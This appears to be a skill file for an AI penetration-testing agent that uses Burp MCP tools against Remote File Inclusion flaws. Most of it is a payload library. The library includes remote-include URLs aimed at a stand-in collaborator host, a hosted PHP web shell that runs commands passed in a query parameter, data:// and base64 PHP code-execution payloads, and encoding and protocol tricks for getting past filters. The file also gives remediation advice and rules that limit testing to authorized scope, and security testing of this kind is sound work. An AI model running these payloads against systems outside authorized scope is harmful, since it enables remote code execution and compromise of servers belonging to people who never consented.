---
skill: remote-file-inclusion
name: Remote File Inclusion (RFI) Testing
version: 1.0.0
category: file
severity: critical
owasp: [A03:2021]
cwe: [CWE-98, CWE-829]
tags: [vapt, file, rfi, include, rce, oob]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints_with_include, collaborator_host, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Remote File Inclusion (RFI)

## Purpose
Detect RFI — server-side include fetches a remote file (attacker
controls) and executes it. RCE-class vulnerability.

## When to Use
- Include-style endpoints (`?page=`, `?lang=`, `?template=`).
- PHP with `allow_url_include=On` (very rare on modern PHP).
- Any language with URL-capable include.
- If `80`/`81` confirmed local include, test RFI as escalation.

## Preconditions & Signals
- Include param accepts URL (`http://`, `ftp://`, `data://`).
- PHP `allow_url_include=On` (default `Off` in PHP 5.2+).
- Java `URL` in `ClassLoader` / `URLClassLoader`.
- Python `importlib` accepting URL? (rare)
- Log / error shows include attempted from URL.

## Agent Workflow
1. **Locate include-style endpoints** — same as `81`.
2. **Baseline** — `?page=about` → renders `about`.
3. **RFI probe** — `?page=http://COLLAB/rfi.txt`
   - Set up collaborator (or host a file on a domain you control).
   - Content: benign marker first (`RFI_TEST`).
   - Observe:
     - OOB callback to collaborator → RFI confirmed.
     - Response contains `RFI_TEST` → RFI confirmed.
     - Error `allow_url_include` → RFI blocked.
     - Error `file_get_contents` failed → RFI blocked.
4. **PHP-only — data:// wrapper** (RCE without external fetch):
   ```
   ?page=data://text/plain,<?php system('id'); ?>
   ```
   (Bypasses network requirement — only needs `allow_url_include=On`.)
5. **RCE confirmation** — host PHP code on collaborator:
   ```
   <?php system('id'); ?>
   ```
   Include → command runs, output visible OR OOB callback.
6. **Bypass filters**:
   - Case: `HTTP://`, `HtTp://`
   - Encoded: `%68ttp://`, `h%74tp://`
   - Double-encoded: `%2568ttp://`
   - `ftp://`, `ftps://`, `gopher://`, `data://`, `phar://`
   - `//` protocol-relative: `?page=//COLLAB/rfi.txt`
   - Null-byte suffix: `?page=http://COLLAB/rfi.txt%00`
7. **Filter bypass — extension check**:
   - `?page=http://COLLAB/rfi.txt?x=.php`
   - `?page=http://COLLAB/rfi.txt#.php`
   - `?page=http://COLLAB/rfi.txt?.php`
8. **Confirm RCE** — command output or OOB.
9. **Evidence** — request, callback log, command output.

## Payload Library

**Basic RFI probe**
```
?page=http://COLLAB/rfi.txt
?page=https://COLLAB/rfi.txt
?page=//COLLAB/rfi.txt
```

**With protocol variations**
```
?page=ftp://COLLAB/rfi.txt
?page=ftps://COLLAB/rfi.txt
?page=gopher://COLLAB:80/_GET%20/rfi.txt
?page=php://filter/...
?page=data://text/plain,RFI_TEST
?page=data://text/plain;base64,UkZJX1RFU1Q=
```

**PHP RCE payload hosted on collaborator**
```
<?php system($_GET['c']); ?>
```
Then: `?page=http://COLLAB/rfi.php&c=id`

**PHP RCE payload via data:// wrapper (no network)**
```
?page=data://text/plain,<?php system('id'); ?>
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
```

**Python payload (if Python include)**
```python
import os
os.system('id')
```

**Node.js payload (if Node include)**
```javascript
require('child_process').execSync('id');
```

**Ruby payload**
```ruby
`id`
```

**Filter bypass — case**
```
HTTP://COLLAB/rfi.txt
HtTp://COLLAB/rfi.txt
hTTp://COLLAB/rfi.txt
```

**Filter bypass — URL encoding**
```
%68ttp://COLLAB/rfi.txt
h%74tp://COLLAB/rfi.txt
%2568ttp://COLLAB/rfi.txt
http%3a%2f%2fCOLLAB%2frfi.txt
```

**Filter bypass — protocol-relative**
```
//COLLAB/rfi.txt
```

**Filter bypass — null byte / suffix**
```
http://COLLAB/rfi.txt%00
http://COLLAB/rfi.txt%00.php
http://COLLAB/rfi.txt?.php
http://COLLAB/rfi.txt#.php
```

**Filter bypass — extension enforcement (if app appends .php)**
```
?page=http://COLLAB/rfi.txt?              (PHP will treat as filename? rare)
?page=http://COLLAB/rfi                   (COLLAB serves rfi as .php)
?page=http://COLLAB/rfi.txt/.php
```
(Depends on how app builds filename.)

**Filter bypass — deny list for `http`**
```
?page=ftp://COLLAB/rfi.txt
?page=data://text/plain,<?php system('id'); ?>
?page=//COLLAB/rfi.txt
?page=hTTp://COLLAB/rfi.txt
?page=http:%2f%2fCOLLAB%2frfi.txt
```

**Filter bypass — deny `://`**
```
?page=http:/\/COLLAB/rfi.txt
?page=http:%2f%2fCOLLAB%2frfi.txt
?page=http:%252f%252fCOLLAB%252frfi.txt
```

**Filter bypass — deny `allow_url_include` (can't bypass — but confirm)**
```
?page=http://COLLAB/rfi.txt
-> PHP warning "allow_url_include=0" → RFI blocked at config level.
-> Report as defense-in-depth working (not a finding).
```

**SSH wrapper (rare)**
```
?page=ssh2.exec://user:pass@host/cmd
```

**JAR / classloader (Java)**
```
?page=http://COLLAB/evil.jar
```
(Class loader fetches remote jar and executes.)

**XSLT (Java, .NET) — remote XSL**
```xml
<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform" version="1.0">
  <xsl:template match="/">
    <xsl:value-of select="document('http://COLLAB/xsl.xml')"/>
  </xsl:template>
</xsl:stylesheet>
```
(Cross-ref `01-xml-injection`.)

**`data://` bypass (PHP — `allow_url_include=On` still required)**
```
?page=data://text/plain,<?php echo 1; ?>
?page=data://text/plain;base64,PD9waHAgZWNobyAxOz8+
```

**Encoded payloads in URL**
```
?page=http://COLLAB/%3C%3Fphp%20system('id');%20%3F%3E
```
(Server fetches, URL-decodes — sends raw PHP.)

**`phar://` deserialization (PHP — no `allow_url_include` needed)**
```
?page=phar:///tmp/upload.phar/payload.php
```
(Requires uploaded phar file. Cross-ref `41-code-injection`.)

**`zip://` + RFI-adjacent**
```
?page=zip://http://COLLAB/evil.zip%23shell.php
```
(Rare — PHP `zip://` only local.)

## Detection & Validation
| Signal | Meaning |
|---|---|
| OOB callback from server | RFI confirmed |
| Response contains collaborator content | RFI confirmed |
| Command output visible | RCE confirmed |
| PHP `allow_url_include` warning | RFI blocked (config) |
| `file_get_contents` failed | RFI blocked |

## False Positives
- `allow_url_include=Off` (default) → not exploitable.
- SSRF (server fetches URL but does not include/execute) → not RFI,
  but data may be reflected — cross-ref SSRF skills.
- Response contains error from fetch — confirm whether file was read
  or included.
- WAF blocks.
- App uses URL fetching for data, not code execution → not RFI.

## Burp MCP Hooks
- `send_http1_request` for each payload.
- `set_active_editor_contents` for Repeater.
- `send_burp_collaborator` for the callback URL.
- `get_burp_collaborator_interactions` to confirm OOB callback.
- **Important**: RFI payloads point at the collaborator. The
  collaborator must serve the payload file. Configure a collaborator
  interaction that returns attacker-controlled content, or use a
  domain you control.

## Reporting
Endpoint, param, technique (basic / data:// / phar://), payload,
callback log, RCE proof, impact (RCE), CVSS.

## Remediation
- `allow_url_include=Off` (PHP default — keep it).
- `allow_url_fopen=Off` if not needed.
- Disable `data://`, `expect://`, `zip://`, `phar://` if unused
  (`disable_functions` doesn't help for include; use `open_basedir`
  and stream wrapper disable).
- Do not pass user input to include.
- Allowlist filenames.
- Resolve include against base dir.
- Use language-native module loading (not path-based) for plugins.
- Sandbox plugin execution.
- Validate URLs strictly.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Use harmless proof (`id`, `whoami`, `hostname`).
- Do not host real malware on collaborator.
- Do not leave webshells on server.
- Stop at proof of RCE.
- Log every request.

## References
- OWASP: "File Inclusion"
- CWE-98 / CWE-829
- PortSwigger: "RFI"
- PHP: `allow_url_include`

## Card

```markdown
---
skill: remote-file-inclusion
card: true
full: full/82-remote-file-inclusion.md
severity: critical
---
# Remote File Inclusion — Card

## Purpose
Include remote file (RCE) — server fetches and executes attacker's
file.

## Load when
- Include-style endpoint
- `allow_url_include=On` (very rare)
- data:// wrapper available
- SSRF confirmed → try RFI

## Signals
- Include param accepts URL
- `?page=http://COLLAB/rfi.txt` → OOB callback
- PHP error `allow_url_include` → RFI blocked

## Top payloads
| Goal | Payload |
|---|---|
| Probe | `?page=http://COLLAB/rfi.txt` |
| Protocol-relative | `?page=//COLLAB/rfi.txt` |
| data:// RCE | `?page=data://text/plain,<?php system('id'); ?>` |
| data:// base64 | `?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==` |
| Bypass deny `http` | `?page=hTTp://COLLAB/rfi.txt` |
| Bypass deny `://` | `?page=http:%2f%2fCOLLAB%2frfi.txt` |

## MCP tools
`send_http1_request`, `set_active_editor_contents`,
`send_burp_collaborator`, `get_burp_collaborator_interactions`.

## Confirmed when
- OOB callback received
- Response contains collaborator content
- `id` output visible (RCE)

## Load full skill for
- Filter bypass catalogue
- Python / Node / Ruby RFI
- XSLT / classloader RFI
- phar:// deserialization

## Cross-refs
- LFI → `81` · Directory traversal → `80`
- XSLT → `01` · Deserialization → `41`
```